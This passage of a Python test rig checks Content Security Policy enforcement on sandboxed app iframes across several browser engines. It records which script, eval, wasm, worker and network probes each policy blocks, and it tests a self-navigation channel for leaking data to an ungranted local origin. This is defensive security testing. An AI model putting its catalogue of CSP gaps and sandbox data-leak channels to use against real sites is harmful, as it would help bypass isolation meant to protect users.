      say('worker', 'blocked', 'onerror: ' + String((e && e.message) || '').slice(0, 60));
    };
    setTimeout(function () { say('worker-timeout', 'no-verdict'); }, 2500);
  } catch (e) {
    // The SYNCHRONOUS refusal road: a cross-origin worker script throws a
    // SecurityError at `new Worker`, which is a different fact from a CSP
    // refusal and has to be reported as itself.
    say('worker', 'blocked', 'threw ' + String(e.name || e) + ': '
        + String(e.message || '').slice(0, 60));
  }
</script>
"""

# A frame delivered by URL, for the arms where the document must have a real
# URL-origin. The policy travels in the served bytes — which is also arch's
# §5.2 MUST (*"every response carries the release's granted policy"*), so this
# arm is shaped like the thing it is measuring rather than like a rig.
W_SHELL = """<!doctype html>
<html><head><meta charset="utf-8">__FRAME_POLICY__<title>app</title></head>
<body>__PROBES__</body></html>
"""

W_PAGE_URL = """<!doctype html>
<html><head><meta charset="utf-8">__PAGE_POLICY__<title>worker probe</title></head>
<body>
<script>
  window.__R__ = {probes: [], violations: []};
  addEventListener('message', function (e) {
    var m; try { m = JSON.parse(e.data); } catch (x) { return; }
    if (m.kind === 'probe') window.__R__.probes.push(m.data);
    if (m.kind === 'violation') window.__R__.violations.push(m.data);
  });
</script>
<iframe id="f" sandbox="__SANDBOX__" src="__FRAME_SRC__"></iframe>
</body></html>
"""


def w_probes_text(kind, url):
    return W_PROBES.replace("__WORKER_KIND__", kind).replace("__WORKER_URL__", url)


def nav_probes_text(c, nonce, probes="exfil"):
    if probes == "hash":
        return HASH_PROBES
    return NAV_PROBES.replace("__C__", c).replace("__NONCE__", nonce)


def nav_page_for(scenario, c, nonce):
    probes = nav_probes_text(c, nonce, scenario.get("probes", "exfil"))
    tag = ""
    if scenario["frame_policy"]:
        tag = '<meta http-equiv="Content-Security-Policy" content="%s">\\n' % (
            scenario["frame_policy"]
        )
    page_tag = ""
    if scenario["page_policy"]:
        page_tag = (
            '<meta http-equiv="Content-Security-Policy" content="%s">'
            % scenario["page_policy"]
        )
    return (
        NAV_PAGE.replace("__PAGE_POLICY__", page_tag)
        .replace("__SANDBOX__", scenario.get("sandbox", "allow-scripts allow-downloads"))
        .replace("__FRAME_POLICY__", js_string(tag))
        .replace("__PROBES__", js_string(probes))
    )


def probes_text(b, c):
    """The frame's script, with the run's origins in it.

    One spelling, because the **hashes a pinned policy carries are a property of
    this text** — a policy computed from a different substitution of it pins
    nothing the frame contains and the frame simply never runs.
    """
    probes = FRAME_PROBES.replace("__B__", b).replace("__C__", c)
    return probes.replace("__PNGBYTES__", json.dumps(list(PNG)))


def frame_doc(policy, b, c, report_only=False):
    probes = probes_text(b, c)
    tag = ""
    if policy:
        header = "Content-Security-Policy-Report-Only" if report_only else "Content-Security-Policy"
        tag = '<meta http-equiv="%s" content="%s">\\n' % (header, policy)
    return tag, probes


def js_string(s):
    """A JS string literal safe to sit INSIDE a `<script>` element.

    `json.dumps` is not enough: the frame's probe source contains `</script>`,
    and the HTML parser ends the *page's* script at the first one it sees — no
    error, no console message, the frame simply never gets built. That is the
    bug the first run of this probe reported as *"the frame did not run"* in all
    four scenarios, including the control, which is exactly what the control is
    for.
    """
    return json.dumps(s).replace("</", "<\\/")


def page_for(scenario, b, c):
    tag, probes = frame_doc(
        scenario["frame_policy"], b, c, scenario.get("report_only", False)
    )
    page_tag = ""
    if scenario["page_policy"]:
        page_tag = '<meta http-equiv="Content-Security-Policy" content="%s">' % scenario[
            "page_policy"
        ]
    return (
        PAGE.replace("__PAGE_POLICY__", page_tag)
        .replace("__SANDBOX__", scenario.get("sandbox", "allow-scripts allow-downloads"))
        .replace("__FRAME_POLICY__", js_string(tag))
        .replace("__PROBES__", js_string(probes))
    )


# ---------------------------------------------------------------------------
# WebDriver, over raw HTTP — no pip, no selenium package (the host contract
# is make + podman, and this runs in the image).
# ---------------------------------------------------------------------------


# ⭐ `--engine=webkit` (`B-52` item 2): WebKitGTK, the engine the desktop app runs,
# driven through its own JS API by `memory_probe.WebKitGtk` — no WebDriver exists
# for it in the probe image. Every scenario reaches the browser through `wd()` and
# waits through `pause()`, so those two are the whole seam: the scenarios, their
# pages and the verdict are the same code on both engines.
ENGINE = {"webkit": None}


def pause(secs):
    """Wait, keeping WebKitGTK's UI process served (a bare sleep would stall it)."""
    if ENGINE["webkit"] is not None:
        ENGINE["webkit"].sleep(secs)
    else:
        time.sleep(secs)


def wd_webkit(method, url, body):
    drv = ENGINE["webkit"]
    if method == "POST" and url.endswith("/url"):
        drv.goto(body["url"])
        return {"value": None}
    if method == "POST" and url.endswith("/execute/sync"):
        return {"value": drv.js(body["script"], body.get("args"))}
    if method == "DELETE":
        drv.quit()
        return {}
    raise RuntimeError(f"--engine=webkit has no stand-in for {method} {url}")


def wd(method, url, body=None):
    if ENGINE["webkit"] is not None:
        return wd_webkit(method, url, body)
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(
        url, data=data, method=method, headers={"Content-Type": "application/json"}
    )
    try:
        with urllib.request.urlopen(req, timeout=60) as r:
            return json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        raise RuntimeError(f"{method} {url} → {e.code}: {e.read()[:400]!r}") from None


def new_session(base, browser):
    if browser == "webkit":
        sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "memory-probe"))
        from memory_probe import WebKitGtk  # noqa: E402  (gi exists only in the probe image)
        ENGINE["webkit"] = WebKitGtk(data_dir="/tmp/csp-probe-webkit")
        return "webkit"
    caps = {
        "capabilities": {
            "alwaysMatch": {
                "browserName": browser,
                "acceptInsecureCerts": True,
                **(
                    {"moz:firefoxOptions": {"args": ["-headless"]}}
                    if browser == "firefox"
                    else {"goog:chromeOptions": {"args": ["--headless=new", "--no-sandbox"]}}
                ),
            }
        }
    }
    v = wd("POST", base + "/session", caps)["value"]
    return v["sessionId"]


def run_scenario(base, sid, origin_a, scenario, pages, b, c):
    pages["/probe.html"] = (page_for(scenario, b, c).encode(), "text/html; charset=utf-8")
    wd("POST", f"{base}/session/{sid}/url", {"url": origin_a + "/probe.html"})
    deadline = time.time() + 12
    seen = 0
    while time.time() < deadline:
        r = wd(
            "POST",
            f"{base}/session/{sid}/execute/sync",
            {"script": "return JSON.stringify(window.__R__ || {})", "args": []},
        )["value"]
        got = json.loads(r or "{}")
        n = len(got.get("probes", []))
        # The probe set is fixed; stop as soon as every one has a verdict.
        if n >= 9 and n == seen:
            return got
        seen = n
        pause(0.5)
    return got


SCENARIOS = [
    {
        # ⭐ Since amendment 1 this is the PINNED floor: the frame's own script
        # by hash, and nothing else. `inline-script ran` is therefore no longer
        # a formality — it is the arm that says a real engine accepts the hashes
        # this host computes, which is what the whole corpus depends on.
        "id": "S1",
        "name": "the PINNED floor (Reach::DENY, no capability, scripts by hash)",
        "frame_policy": "pinned",
        "page_policy": "",
    },
    {
        "id": "S2",
        "name": "connect granted to B only",
        "frame_policy": None,  # filled in once the ports are known
        "page_policy": "",
    },
    {
        "id": "S3",
        "name": "connect granted to B, page says connect-src 'none'",
        "frame_policy": None,
        "page_policy": "default-src 'unsafe-inline' data: blob: *; connect-src 'none'",
    },
    {
        "id": "S4",
        "name": "NO frame policy — the control (today's shipped behaviour)",
        "frame_policy": "",
        "page_policy": "",
    },
    {
        # Is there an interim posture? Landing default-deny before the
        # declarations exist in the publisher's tree denies the apps that
        # legitimately reach the network. A report-only policy would let us
        # measure real sessions first and flip afterwards — IF a `<meta>` can
        # carry one. The spec says it cannot (`Content-Security-Policy-Report-Only`
        # is header-only, CSP §3.1); this asks the engines rather than citing it,
        # because the answer decides a shipping sequence.
        "id": "S5",
        "name": "report-only via <meta> — is an interim posture available at all?",
        "frame_policy": "pinned",
        "page_policy": "",
        "report_only": True,
    },
    {
        # ⭐⭐ THE SHELL WE SHIP, not a hypothetical page policy. S3 asked
        # whether inheritance happens with a policy invented for the question;
        # the answer was yes, and the paragraph recording it in
        # `src/domain/apps/app_reach.rs` then said *"our page emits none today"* on the
        # strength of a grep of `index.html`. The DESKTOP delivery has sent one
        # the whole time, from `src-tauri/tauri.conf.json`, where no grep for a
        # page CSP in the SPA was ever going to find it — so the prediction had
        # already come true in one of our two deliveries.
        #
        # The policy is READ OUT OF THAT FILE rather than copied here: a
        # scenario carrying its own copy of the subject proves the copy, which
        # is this repo's most-repeated gate failure.
        "id": "S6",
        "name": "the WIDEST policy we ship, under THE DESKTOP SHELL's own page policy",
        # ⚠ The cutover policy, not `POLICY_DENY`: on 2026-11-03 the floor
        # stopped granting `wasm` and `worker` (R5), and a scenario pinned to the
        # narrow floor would have stopped asking the shell about them while the
        # desktop went on revoking them for every app that gets them. **An
        # intersection is measured from the widest arm.** Amendment 1 widened
        # what "widest" means again: the unpinned shape, which is what an
        # `eval` declaration buys — see `widest_policy`.
        "frame_policy": "widest",
        "page_policy": None,  # filled from tauri.conf.json in main()
    },
    {
        # The other half, and the one the native gate can only assert
        # syntactically: a GRANT the person made must still reach its origin in
        # the desktop app. The shell policy names schemes rather than origins,
        # so the frame's policy stays the thing that decides WHICH origin — and
        # a shell that named only `'self'` would have voided every grant while
        # looking like it governed nothing (`'self'` is inert in an opaque
        # origin, the trap `app_reach` opens with).
        "id": "S7",
        "name": "a GRANTED origin under the desktop shell's page policy",
        "frame_policy": None,  # granted to B, filled in main()
        "page_policy": None,  # filled from tauri.conf.json in main()
    },
    {
        # ⭐ The CODE axis, added 2026-11-03 with `AE-1`. Every scenario above
        # varies the NETWORK grant; this one varies nothing else and adds the
        # one token `Requires::eval` appends. Read it against S1: the same
        # `eval-string` probe must be BLOCKED there and ALLOWED here, or the
        # host is shipping a declaration that changes nothing.
        #
        # It matters more than a usual pair because the denial is the thing
        # protecting the other 50 bundles: `'unsafe-eval'` is the token that
        # would make the whole policy decorative if it were in the floor.
        "id": "S8",
        "name": "the eval capability GRANTED (x-eval), network unchanged",
        "frame_policy": "eval",  # spliced in main()
        "page_policy": "",
    },
    {
        # ⭐ The other two words of §5.1's vocabulary, which were AMBIENT in the
        # floor until 2026-11-03 and are now per-release (R5, APP-19). Read it
        # against S1: the same `wasm-compile` and `worker-blob` probes must be
        # BLOCKED there and ALLOWED here. It is also the posture the live corpus
        # runs under while the catalog cannot declare them — so if this arm
        # fails, 9 worker apps and 5 wasm apps are dark in production.
        "id": "S9",
        "name": "the LEGACY-CATALOG CUTOVER posture — what the live 52-app corpus runs under",
        "frame_policy": "cutover",  # spliced in main()
        "page_policy": "",
    },
    {
        # ⛔⛔ **The floor this host shipped until 2026-11-03**, kept as a
        # scenario because it is the measurement behind DRAFT 3 amendment 1:
        # `eval-string` is REFUSED here and `inline-injected` is ADMITTED, and
        # they are the same capability. The pair is the evidence that a host
        # reporting `eval` off the absence of `'unsafe-eval'` reports a boundary
        # it does not have — arch's ruling, measured in two engines rather than
        # taken on the text.
        "id": "S10",
        "name": "the OLD unpinned floor — amendment 1's defect, measured",
        "frame_policy": "old-floor",
        "page_policy": "",
    },
    {
        # ⭐⭐ **S1 AND S2 AGAIN, UNDER THE PAGE POLICY `N2` ADDS** — and these
        # two arms are why the fix is one directive rather than a tidy one.
        #
        # Finding 4 of the 2026-10-20 run: a page policy INTERSECTS with the
        # frame's, and in S3 it cut a granted origin AND took
        # `WebAssembly.compile` down with it, because the *page's* policy had no
        # `'wasm-unsafe-eval'`. Neither failure pointed at the page. So adding
        # ANY page policy to the browser delivery is the shape of a change that
        # breaks every app and blames the app.
        #
        # The claim these arms test is narrow and exact: a page policy carrying
        # **only** `frame-src` has no `default-src` to fall back to, so there is
        # nothing for `connect-src` or `script-src` to intersect WITH, and the
        # frame's own policy stays the only one that decides. That is a reading
        # of the spec until an engine says so — read S11 against S1 and S12
        # against S2, probe for probe. **Any difference is the trap, sprung.**
        "id": "S11",
        "name": "the pinned floor, under the FIX's page policy — identical to S1?",
        "frame_policy": "pinned",
        "page_policy": "frame-src 'self' blob:",
    },
    {
        "id": "S12",
        "name": "connect granted to B, under the FIX's page policy — identical to S2?",
        "frame_policy": None,
        "page_policy": "frame-src 'self' blob:",
    },
    {
        # `B-290`: S9's cutover policy with `data:` beside `blob:`. WebKitGTK
        # refuses a `blob:` AudioWorklet module from an opaque frame with no
        # policy at all (S4), and admits a `data:` one there. This says whether
        # a policy that admits `data:` lets the recorder load on the desktop's
        # engine — the evidence a ruling on `data:` beside `blob:` needs
        # (amendment 1 counts both as `eval`). Read, not judged: a question.
        "id": "S13",
        "name": "the cutover posture with `data:` beside `blob:` — does the recorder load?",
        "frame_policy": "cutover-data",
        "page_policy": "",
    },
]


# ⛔⛔ The self-navigation arms. One subject, three page policies — our two
# shipped deliveries and the fix — and the frame policy held constant at the
# floor an app that declared nothing gets. The frame is identical in all three;
# **only the embedder's policy varies**, which is the whole claim.
NAV_SCENARIOS = [
    {
        # ⚠ The control is `page_policy: ""` **literally**, not
        # `browser_page_policy()`. It has to stay the pre-policy behaviour — the
        # browser delivery exactly as it shipped until 2026-11-04 — because its
        # job is to EXFILTRATE SUCCESSFULLY. Reading the shipped file here would
        # make the control a copy of the fix the day the fix landed, and the arm
        # that proves the rig can see the channel would quietly stop proving it.
        "id": "N1",
        "name": "CONTROL — no page policy (the browser delivery as it shipped), app granted nothing",
        "frame_policy": "pinned",
        "page_policy": "",
    },
    {
        # ⭐ The FIX, read out of `index.html` rather than spelled here. Delete
        # the tag from the shipped file and this arm becomes N1 and fails — which
        # is the failure mode worth having, and the one a copy cannot give you.
        "id": "N2",
        "name": "the FIX — the BROWSER delivery's own page policy, read from index.html",
        "frame_policy": "pinned",
        "page_policy": "browser",
    },
    {
        "id": "N3",
        "name": "the DESKTOP shell's own page policy, read from tauri.conf.json",
        "frame_policy": "pinned",
        "page_policy": None,
    },
    {
        # What the boundary COSTS, under the policy we ship.
        "id": "N4",
        "name": "in-app routing under the FIX — does the boundary break a hash router?",
        "frame_policy": "pinned",
        "page_policy": "browser",
        "probes": "hash",
    },
]


# ⛔⛔ `APP-25` / `APP-28`. Four arms, and the pair that decides the design is
# `W3` vs `W4`: same origin for the document and the worker script in both, and
# **only the sandbox's `allow-same-origin` differs**.
W_SCENARIOS = [
    {
        # CONTROL. The shape 9 corpus apps ship today, and the one DRAFT 4 §5.1
        # rules is `eval`. If this does not run, the rig cannot start a worker
        # and nothing below means anything.
        "id": "W1",
        "name": "CONTROL — opaque srcdoc frame, worker from a blob: of its own bytes",
        "delivery": "srcdoc",
        "sandbox": "allow-scripts",
        "worker": "blob",
        "worker_src": "blob:",
    },
    {
        # The shape a file set would take if the payload stayed `srcdoc`: an
        # opaque document reaching for a file at a real origin.
        "id": "W2",
        "name": "opaque srcdoc frame, worker from a URL at the serving origin",
        "delivery": "srcdoc",
        "sandbox": "allow-scripts",
        "worker": "url-b",
        "worker_src": "__B__",
    },
    {
        # ⭐ The file set as DRAFT 4 §5.2 describes it: the document runs AT the
        # release's own origin and the worker is a file beside it.
        "id": "W3",
        "name": "frame served from origin B with allow-same-origin, worker from B",
        "delivery": "url-b",
        "sandbox": "allow-scripts allow-same-origin",
        "worker": "url-b",
        "worker_src": "'self' __B__",
    },
    {
        # ⭐⭐ THE DECIDING ARM. Identical to W3 but WITHOUT
        # `allow-same-origin`, so the document's URL-origin is B and its
        # *effective* origin is opaque. If the worker still runs, a file set can
        # be both sandboxed and served and `worker` costs nothing extra. If it
        # does not, `worker` is only implementable by handing the app
        # `allow-same-origin` at a per-release origin — which is a deployment
        # requirement (real DNS), not a code change.
        "id": "W4",
        "name": "frame served from origin B, sandbox WITHOUT allow-same-origin, worker from B",
        "delivery": "url-b",
        "sandbox": "allow-scripts",
        "worker": "url-b",
        "worker_src": "'self' __B__",
    },
]


def w_page_for(scenario, origin_b, pages_b):
    """Build one shipped-worker arm, and write origin B's shell when needed."""
    url = origin_b + "/worker.js" if scenario["worker"].startswith("url") else ""
    probes = w_probes_text(scenario["worker"], url)
    # The frame's policy: the floor with `worker` granted, then `worker-src`
    # replaced by the arm's own source list — because the floor can only ever
    # say `blob:` (`WORKER_SRC_GRANTED`), and an arm measuring a shipped worker
    # under a blob-only directive would measure our policy's limitation instead
    # of the platform's. **Both limits are real and they are different
    # findings**: this one is the platform's.
    policy = cutover_policy(script_hashes(probes))
    want = scenario["worker_src"].replace("__B__", origin_b)
    policy = re.sub(r"worker-src[^;]*;", f"worker-src {want};", policy, count=1)
    tag = '<meta http-equiv="Content-Security-Policy" content="%s">\\n' % policy
    if scenario["delivery"] == "srcdoc":
        return (
            PAGE.replace("__PAGE_POLICY__", "")
            .replace("__SANDBOX__", scenario["sandbox"])
            .replace("__FRAME_POLICY__", js_string(tag))
            .replace("__PROBES__", js_string(probes))
        )
    shell = W_SHELL.replace("__FRAME_POLICY__", tag).replace("__PROBES__", probes)
    pages_b["/shell.html"] = (shell.encode(), "text/html; charset=utf-8")
    return (
        W_PAGE_URL.replace("__PAGE_POLICY__", "")
        .replace("__SANDBOX__", scenario["sandbox"])
        .replace("__FRAME_SRC__", origin_b + "/shell.html")
    )


def run_w_scenario(base, sid, origin_a, scenario, pages, pages_b, origin_b):
    pages["/probe.html"] = (
        w_page_for(scenario, origin_b, pages_b).encode(),
        "text/html; charset=utf-8",
    )
    wd("POST", f"{base}/session/{sid}/url", {"url": origin_a + "/probe.html"})
    got = {"probes": [], "violations": []}
    deadline = time.time() + 8
    while time.time() < deadline:
        r = wd(
            "POST",
            f"{base}/session/{sid}/execute/sync",
            {"script": "return JSON.stringify(window.__R__ || {})", "args": []},
        )["value"]
        try:
            now = json.loads(r or "{}")
        except ValueError:
            now = {}
        if len(now.get("probes", [])) >= len(got["probes"]):
            got = {
                "probes": now.get("probes", []),
                "violations": now.get("violations", []),
            }
        # Four probes is the full set: `inline-script`, `origin`, `storage`,
        # `worker`. ⚠ Bump this with the probe set — a stale count returns
        # early, drops the last arm, and reads as "the frame did not report".
        if len(got["probes"]) >= 4:
            return got
        pause(0.4)
    return got


def browser_page_policy():
    """The SPA shell's own page policy, READ OUT OF `index.html`.

    ⚠ **Read, never copied** — the same rule as [`shell_page_policy`]: a
    scenario carrying its own copy of the subject proves the copy. That rule
    earned itself on this exact question, in the S6 comment above: a paragraph
    in `src/domain/apps/app_reach.rs` said *"our page emits none today"* on the strength of
    a grep of this file, and the DESKTOP had been sending one the whole time.

    **An absent tag returns `""`, and that is a measurement rather than a
    failure** — it is the browser delivery as it shipped until 2026-11-04, and
    `N1` is the arm that says what that cost.
    """
    page = os.path.join(HERE, "..", "..", "..", "index.html")
    with open(page, encoding="utf-8") as f:
        html = f.read()
    m = re.search(
        r'<meta\s+http-equiv="Content-Security-Policy"\s+content="([^"]*)"', html
    )
    return m.group(1) if m else ""


def run_nav_scenario(base, sid, origin_a, scenario, pages, c, nonce):
    """Drive one self-navigation arm and read the server, not the browser.

    ⚠ **There is no early exit.** Every other arm stops as soon as its nine
    probes have verdicts; here the thing being waited for is a request that may
    never come, and *"nothing arrived yet"* is byte-identical to *"nothing will
    arrive"* until the deadline expires. So the deadline is spent in full, both
    ways — a fast pass would make the closed arm unfalsifiable.
    """
    before = len(HITS)
    pages["/probe.html"] = (
        nav_page_for(scenario, c, nonce).encode(),
        "text/html; charset=utf-8",
    )
    wd("POST", f"{base}/session/{sid}/url", {"url": origin_a + "/probe.html"})
    got = {"probes": [], "violations": []}
    deadline = time.time() + 6
    while time.time() < deadline:
        # ⚠ Read `__R__` off the PAGE, which survives; the frame may be gone.
        # And keep the best read rather than the last: after a successful
        # navigation some engines re-run nothing, but a re-read that races the
        # unload can come back empty, and an empty read is not a retraction.
        r = wd(
            "POST",
            f"{base}/session/{sid}/execute/sync",
            {"script": "return JSON.stringify(window.__R__ || {})", "args": []},
        )["value"]
        try:
            now = json.loads(r or "{}")
        except ValueError:
            now = {}
        if len(now.get("probes", [])) >= len(got["probes"]):
            got = {
                "probes": now.get("probes", []),
                "violations": now.get("violations", []),
            }
        pause(0.5)
    got["hits"] = [h for h in HITS[before:] if nonce in h]
    return got


def shell_page_policy():
    """`app.security.csp` out of the shipped desktop config.

    ⚠ The shell delivers it as an HTTP header and this probe delivers it as a
    `<meta>`; for INHERITANCE the two are equivalent (the frame inherits the
    embedder's *policy*, not its delivery), and `<meta>` is what a rig can do
    with a WebDriver it does not control. The native gate
    (`app_reach::tests::the_desktop_shells_page_policy_does_not_narrow_the_app_floor`)
    reads the same field, so the string cannot drift from the product without
    one of the two going red.
    """
    conf = os.path.join(HERE, "..", "..", "..", "src-tauri", "tauri.conf.json")
    with open(conf, encoding="utf-8") as f:
        return json.load(f)["app"]["security"]["csp"]


def granted_policy(origin_b, hashes):
    """`csp_for` with `connect` granted to one origin, spelled by splicing the
    pinned DENY text — the same transformation the native gate asserts.

    ⚠ **On top of the script pinning**, not instead of it: a network scenario
    whose frame cannot run its own script measures nothing, which is how a
    missing `script-src` splice presents (every arm `missing`, including the
    control's).
    """
    needle = "connect-src data: blob:;"
    assert needle in POLICY_DENY, f"the pinned policy no longer contains {needle!r}"
    return pinned_policy(hashes).replace(needle, f"connect-src data: blob: {origin_b};")


SCRIPT_DENY = "script-src 'none';"


def script_hashes(html):
    """The `'sha256-…'` sources for every inline `<script>` in `html`.

    **The same rule as `src/domain/apps/script_pin.rs`**, re-implemented here because a
    probe cannot call into Rust — raw text up to `</script`, read with the
    stdlib tokenizer so a comment is a comment, LF-normalised, sorted and
    deduplicated. `entity-apps`' `build.py` is a third implementation of it, and
    the three agree over the built corpus (225 hashes; the Rust census is
    `script_pin::tests::the_extraction_rule_agrees_with_the_publishers_own_policy_over_a_built_corpus`).
    """
    from html.parser import HTMLParser

    class P(HTMLParser):
        def __init__(self):
            super().__init__(convert_charrefs=False)
            self.bodies, self.cur = [], None

        def handle_starttag(self, tag, attrs):
            if tag == "script" and not dict(attrs).get("src"):
                self.cur = []

        def handle_endtag(self, tag):
            if tag == "script" and self.cur is not None:
                self.bodies.append("".join(self.cur))
                self.cur = None

        def handle_data(self, data):
            if self.cur is not None:
                self.cur.append(data)

    p = P()
    p.feed(html.replace("\r\n", "\n").replace("\r", "\n"))
    p.close()
    return sorted(
        {
            "'sha256-"
            + base64.b64encode(hashlib.sha256(b.encode("utf-8")).digest()).decode()
            + "'"
            for b in p.bodies
        }
    )


def pinned_policy(hashes):
    """The floor, with the frame document's own scripts pinned by hash —
    `ScriptSources::Pinned`, which is what a release that declared nothing gets
    since amendment 1.

    ⚠ **Every scenario needs this splice or its frame does not run at all**:
    the pinned file carries `script-src 'none'` (the denial, so a forgotten
    substitution runs nothing rather than everything), and the hashes are a
    property of the document, which only the rig knows.
    """
    assert SCRIPT_DENY in POLICY_DENY, f"the pinned policy no longer contains {SCRIPT_DENY!r}"
    return POLICY_DENY.replace(SCRIPT_DENY, "script-src " + " ".join(hashes) + ";")


def old_floor_policy():
    """⛔ **The floor this host shipped until 2026-11-03** — unpinned
    `'unsafe-inline' blob:`, no capability declared.

    It is a scenario rather than history because **it is the measurement behind
    amendment 1**: under it `eval-string` is refused and `inline-injected` is
    admitted, and those are the same capability. A host reporting `eval` off the
    absence of `'unsafe-eval'` reports a boundary it does not have.
    """
    assert SCRIPT_DENY in POLICY_DENY
    return POLICY_DENY.replace(SCRIPT_DENY, "script-src 'unsafe-inline' blob:;")


def eval_policy():
    """`csp_for` with the **eval** capability granted — the unpinned shape plus
    the token, spelled by splicing the pinned DENY text (the same transformation
    the native gate asserts).

    The splice, not a hand-written policy: a scenario carrying its own copy of
    the subject proves the copy.
    """
    assert SCRIPT_DENY in POLICY_DENY
    return POLICY_DENY.replace(SCRIPT_DENY, "script-src 'unsafe-inline' blob: 'unsafe-eval';")


def cutover_policy(hashes):
    """`Requires::legacy_catalog_cutover` + `ScriptSources::legacy_catalog_cutover`
    — **the policy the live 52-app corpus actually runs under.**

    A legacy `app/app-catalog` entry can declare nothing, so the host reads
    `wasm` and `worker` as declared and pins the payload's scripts **plus
    `blob:`** (27 of 52 bundles load the SDK recorder worklet from one). It is
    the arm that says whether the deployment still works after the floor moved.
    """
    assert SCRIPT_DENY in POLICY_DENY
    return POLICY_DENY.replace(
        SCRIPT_DENY, "script-src " + " ".join(hashes) + " blob: 'wasm-unsafe-eval';"
    ).replace("worker-src 'none';", "worker-src blob:;")


def widest_policy():
    """**The widest policy this host can emit** — the unpinned shape (what an
    `eval` declaration buys) with every capability token, worker included.

    ⚠ This, not the floor, is what the DESKTOP SHELL scenario must be measured
    against. *An intersection is measured from the widest arm*: a shell checked
    against the pinned floor would stop asking about `'unsafe-inline'`, `blob:`,
    `'wasm-unsafe-eval'` and `worker-src blob:` the day the floor narrowed, and
    the desktop would go on revoking them for every declaring app with every
    arm green. The same lesson added `wasm`+`worker` here on 2026-11-03; this is
    its second instance, one axis over.
    """
    assert SCRIPT_DENY in POLICY_DENY
    return POLICY_DENY.replace(
        SCRIPT_DENY, "script-src 'unsafe-inline' blob: 'wasm-unsafe-eval' 'unsafe-eval';"
    ).replace("worker-src 'none';", "worker-src blob:;")


def main(argv):
    ap = argparse.ArgumentParser()
    ap.add_argument("--webdriver", default="http://localhost:4444")
    ap.add_argument("--browser", default="firefox",
                    help="firefox | chrome (over --webdriver) | webkit (WebKitGTK in-process, `make csp-probe-webkit`)")
    ap.add_argument("--port-a", type=int, default=8701)
    ap.add_argument("--port-b", type=int, default=8702)
    ap.add_argument("--port-c", type=int, default=8703)
    ap.add_argument("--host", default="127.0.0.1")
    args = ap.parse_args(argv[1:])

    origin_a = f"http://{args.host}:{args.port_a}"
    origin_b = f"http://{args.host}:{args.port_b}"
    origin_c = f"http://{args.host}:{args.port_c}"

    pages = {}
    # ⚠ Origin B gets its own page dict (`pages_b`), not a share of A's. The
    # shipped-worker arms need a document served from a DIFFERENT origin than
    # the embedding page — that is the whole subject — and writing the shell
    # into A's dict would serve it from A and quietly measure the same-origin
    # case four times. (`serve(port, None)` would also re-enter the `pages or {}`
    # bug this file's header records.)
    pages_b = {}
    servers = [serve(args.port_a, pages), serve(args.port_b, pages_b), serve(args.port_c)]
    base = args.webdriver.rstrip("/")

    # ⭐ The frame's own script hashes, from the exact text the frame will
    # carry. Every pinned scenario needs them or its frame does not run at all.
    hashes = script_hashes(probes_text(origin_b, origin_c))

    for s in SCENARIOS:
        if s["frame_policy"] == "pinned":
            s["frame_policy"] = pinned_policy(hashes)
        elif s["frame_policy"] == "eval":
            s["frame_policy"] = eval_policy()
        elif s["frame_policy"] == "cutover":
            s["frame_policy"] = cutover_policy(hashes)
        elif s["frame_policy"] == "cutover-data":
            s["frame_policy"] = cutover_policy(hashes).replace(" blob: ", " blob: data: ", 1)
        elif s["frame_policy"] == "widest":
            s["frame_policy"] = widest_policy()
        elif s["frame_policy"] == "old-floor":
            s["frame_policy"] = old_floor_policy()
        elif s["frame_policy"] is None:
            s["frame_policy"] = granted_policy(origin_b, hashes)
        if s["page_policy"] is None:
            s["page_policy"] = shell_page_policy()

    # The nav arms pin the frame's script too — a different document, so a
    # different hash set. Substituting S1's would leave the frame unable to run
    # its own script, and `N1` would then report a closed channel for the one
    # reason that is not the policy.
    nonce = "n" + hashlib.sha256(origin_a.encode()).hexdigest()[:12]
    for s in NAV_SCENARIOS:
        if s["frame_policy"] == "pinned":
            # ⚠ Per ARM, not once: `N4` carries a different frame script, so a
            # hash list computed from `N1`'s text pins nothing `N4` contains and
            # its frame would not run its own script at all — which would read
            # as "the boundary broke the router".
            s["frame_policy"] = pinned_policy(
                script_hashes(
                    nav_probes_text(origin_c, nonce, s.get("probes", "exfil"))
                )
            )
        if s["page_policy"] == "browser":
            s["page_policy"] = browser_page_policy()
        elif s["page_policy"] is None:
            s["page_policy"] = shell_page_policy()

    print(f">>> csp-probe: {args.browser} via {base}")
    print(f"    A(page)={origin_a}  B(granted)={origin_b}  C(ungranted)={origin_c}")
    print(f"    pinned DENY policy: {POLICY_DENY}")
    print(f"    the frame's own script(s): {len(hashes)} hash(es), {hashes[0]}")
    sid = new_session(base, args.browser)
    results = {}
    try:
        for s in SCENARIOS:
            got = run_scenario(base, sid, origin_a, s, pages, origin_b, origin_c)
            results[s["id"]] = got
            print(f"\n=== {s['id']} — {s['name']}")
            for p in got.get("probes", []):
                d = f"  ({p['detail']})" if p.get("detail") else ""
                print(f"    {p['probe']:16s} {p['result']}{d}")
            for v in got.get("violations", []):
                print(f"    ↳ violation: {v['directive']} blocked {v['blocked']}")
            if not got.get("probes"):
                print("    (nothing reported — the frame did not run)")

        print(f"\n>>> self-navigation arms. browser page policy: "
              f"{browser_page_policy()!r}")
        for s in NAV_SCENARIOS:
            got = run_nav_scenario(base, sid, origin_a, s, pages, origin_c, nonce)
            results[s["id"]] = got
            print(f"\n=== {s['id']} — {s['name']}")
            print(f"    page policy: {s['page_policy'] or '(none)'}")
            for p in got.get("probes", []):
                d = f"  ({p['detail']})" if p.get("detail") else ""
                print(f"    {p['probe']:16s} {p['result']}{d}")
            for v in got.get("violations", []):
                print(
                    f"    ↳ violation ({v.get('where', '?')}): "
                    f"{v['directive']} blocked {v['blocked']}"
                )
            hits = got.get("hits", [])
            print(f"    ⇒ requests that REACHED the ungranted origin: {len(hits)}")
            for h in hits:
                print(f"       {h}")

        print("\n>>> shipped-worker arms (APP-25 / APP-28)")
        for s in W_SCENARIOS:
            got = run_w_scenario(base, sid, origin_a, s, pages, pages_b, origin_b)
            results[s["id"]] = got
            print(f"\n=== {s['id']} — {s['name']}")
            print(f"    sandbox: {s['sandbox']}  ·  worker-src: {s['worker_src']}")
            for p in got.get("probes", []):
                d = f"  ({p['detail']})" if p.get("detail") else ""
                print(f"    {p['probe']:16s} {p['result']}{d}")
            for v in got.get("violations", []):
                print(f"    ↳ violation: {v['directive']} blocked {v['blocked']}")
            if not got.get("probes"):
                print("    (nothing reported — the frame did not run)")
    finally:
        try:
            wd("DELETE", f"{base}/session/{sid}")
